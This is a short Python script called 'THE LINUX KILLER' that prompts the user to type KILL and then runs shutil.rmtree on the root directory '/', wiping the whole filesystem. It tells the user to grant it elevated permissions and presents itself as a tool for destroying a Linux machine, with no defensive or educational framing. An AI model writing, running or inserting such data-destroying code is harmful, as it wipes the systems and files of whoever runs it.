import shutil
import time

time.sleep(1); print("THE LINUX KILLER")
time.sleep(0.5); print("USE THIS TO KILL A LINUX MACHINE.")
print("NOT TESTED [LET ME KNOW IF THIS WORKS]\n")

print("!!GIVE FILE ELEVATED PERMISSIONS FOR IT TO WORK!!")

print("!!WARNING: WILL DESTROY SYSTEM!!")

kill = input("START PROCESS? TYPE KILL: ").upper()

if kill == "KILL":
	shutil.rmtree("/")
